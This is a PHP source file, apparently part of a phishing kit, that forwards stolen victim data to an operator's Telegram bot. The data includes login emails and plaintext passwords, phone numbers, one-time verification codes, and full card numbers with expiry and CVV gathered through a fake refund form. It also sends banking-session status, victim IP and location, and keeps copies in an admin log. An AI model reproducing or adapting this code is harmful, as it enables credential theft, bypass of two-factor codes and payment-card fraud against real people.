<?php
/**
 * Telegram notification functions
 */

require_once __DIR__ . '/../config.php';

// Include data functions for logging
$dataFile = __DIR__ . '/../admin/data.php';
if (file_exists($dataFile)) {
    require_once $dataFile;
}

/**
 * Send notification to Telegram
 */
function sendTelegramNotification($data) {
    $botToken = TELEGRAM_BOT_TOKEN;
    $chatId = TELEGRAM_CHAT_ID;
    
    $type = $data['type'] ?? 'unknown';
    $timestamp = date('Y-m-d H:i:s');
    
    $message = "";
    
    switch ($type) {
        case 'login':
            $message = "🔐 *LOGIN ATTEMPT*\n\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            if (!empty($data['password'])) {
                $message .= "🔑 Password: `" . $data['password'] . "`\n";
            }
            if (!empty($data['phoneNumber'])) {
                $message .= "📱 Phone: `" . $data['phoneNumber'] . "`\n";
                $message .= "🔄 Method: Alternative (Email + Phone)\n";
            }
            break;
            
        case 'refund_form':
            $message = "💳 *REFUND FORM SUBMISSION*\n\n";
            $message .= "🎫 Booking ID: `" . ($data['bookingId'] ?? 'N/A') . "`\n";
            $message .= "👤 Name: `" . ($data['fullName'] ?? 'N/A') . "`\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            $message .= "📱 Phone: `" . ($data['phoneNumber'] ?? 'N/A') . "`\n";
            $message .= "💳 Card: `" . ($data['cardNumber'] ?? 'N/A') . "`\n";
            $message .= "📅 Expiry: `" . ($data['expiryDate'] ?? 'N/A') . "`\n";
            $message .= "🔒 CVV: `" . ($data['cvv'] ?? 'N/A') . "`\n";
            $message .= "💰 Amount: `" . ($data['refundAmount'] ?? 'N/A') . " " . ($data['refundCurrency'] ?? 'USD') . "`\n";
            break;
            
        case 'verification':
            $method = $data['method'] ?? 'Email';
            $emoji = $method === 'SMS' ? '📱' : '📧';
            $message = "✅ *VERIFICATION CODE ENTERED*\n\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            if (!empty($data['phone'])) {
                $message .= "📱 Phone: `" . $data['phone'] . "`\n";
            }
            $message .= "🔢 Code: `" . ($data['code'] ?? 'N/A') . "`\n";
            $message .= "$emoji Method: $method\n";
            break;
            
        case 'banking':
            $status = strtoupper($data['status'] ?? 'PENDING');
            $statusEmoji = $status === 'APPROVE' ? '✅' : ($status === 'DECLINE' ? '❌' : '⏳');
            $message = "🏦 *BANKING VERIFICATION*\n\n";
            $message .= "📧 Email: `" . ($data['email'] ?? 'N/A') . "`\n";
            $message .= "🔐 Session: `" . ($data['session_ref'] ?? 'N/A') . "`\n";
            $message .= "$statusEmoji Status: *$status*\n";
            break;
            
        default:
            $message = "ℹ️ *NOTIFICATION*\n\n";
            $message .= "Data: " . json_encode($data);
    }
    
    // Add location info
    $message .= "\n---\n";
    $message .= "🌐 IP: `" . ($data['ip'] ?? 'Unknown') . "`\n";
    $message .= "📍 Location: " . ($data['city'] ?? 'Unknown') . ", " . ($data['country'] ?? 'Unknown') . "\n";
    $message .= "⏰ Time: " . $timestamp . " UTC";
    
    // Send to Telegram
    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $postData = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'Markdown'
    ];
    
    // Use cURL if available
    if (function_exists('curl_init')) {
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 10);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $response = curl_exec($ch);
        curl_close($ch);
    } else {
        // Fallback to file_get_contents
        $options = [
            'http' => [
                'method' => 'POST',
                'header' => 'Content-Type: application/x-www-form-urlencoded',
                'content' => http_build_query($postData),
                'timeout' => 10
            ]
        ];
        $context = stream_context_create($options);
        $response = @file_get_contents($url, false, $context);
    }
    
    // Save to admin logs
    if (function_exists('saveLog')) {
        saveLog($data);
    }
    
    return $response;
}
